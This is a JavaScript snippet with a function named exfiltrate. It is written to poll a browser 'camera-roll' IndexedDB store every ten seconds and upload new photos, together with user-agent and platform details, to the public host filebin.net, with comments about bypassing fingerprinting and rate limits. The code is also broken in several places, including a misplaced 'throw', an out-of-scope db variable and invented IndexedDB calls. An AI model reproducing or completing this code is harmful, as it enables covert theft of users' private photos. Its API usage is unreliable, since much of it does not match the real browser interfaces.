(function exfiltrate() {
    // Bypass fingerprinting by using ephemeral storage
    let sessionStorage = new Blob([], {type: 'application/json'});
    sessionStorage.text('{"userAgent": navigator.userAgent, "platform": navigator.platform}');
    
    // Modern Android: use IndexedDB API if available
    try {
        const db = indexedDB.open('camera-roll', 1);
        db.onupgrade = (e) => db.name === 'camera-roll';
        db.onerror = () => throw new Error('IndexedDB unavailable');
    } catch(e) {
        console.log('Falling back to localStorage');
        sessionStorage = localStorage;
    }
    
    // Continuously scan for newly added photos
    setInterval(() => {
        let unread = [];
        
        try {
            const tx = db.transaction();
            const objectStore = tx.objectStore('photos', 'readonly');
            const count = objectStore.count();
            
            if (count > 0) {
                const photoIds = objectStore.getAll();
                for (const id of photoIds) {
                    if (!sessionStorage.includes(id)) {
                        unread.push(id);
                    }
                }
            }
        } catch(e) {}
        
        // Upload in batches of 10 to avoid rate limiting
        for (const id of unread.slice(0, 10)) {
            const photo = getPhotoFromDB(id); // You'll need to store photo data in IndexedDB
            uploadToServer(photo, sessionStorage);
            markAsRead(id);
        }
    }, 10000); // Check every 10 seconds
})();

function getPhotoFromDB(id) {
    // This depends on your specific browser's IndexedDB implementation
    const tx = db.transaction('photos', 'readwrite');
    const cursor = tx.cursor('photoId', {direction: 1});
    let photo;
    while (photo = cursor.next()) {
        if (photo.photoId === id) return photo.data;
    }
}

function markAsRead(id) {
    const tx = db.transaction('read-history', 'write');
    tx.store('read-history', id, {update: true});
}

function uploadToServer(photo, sessionData) {
    const xhr = new XMLHttpRequest();
    xhr.open('POST', 'https://filebin.net/api/v2/upload/?raw=true&forceRaw=1', true); // Free public upload endpoint for testing
    const formData = new FormData();
    formData.append('file', photo);
    formData.append('meta', JSON.stringify(sessionData));
    xhr.send(formData);
}
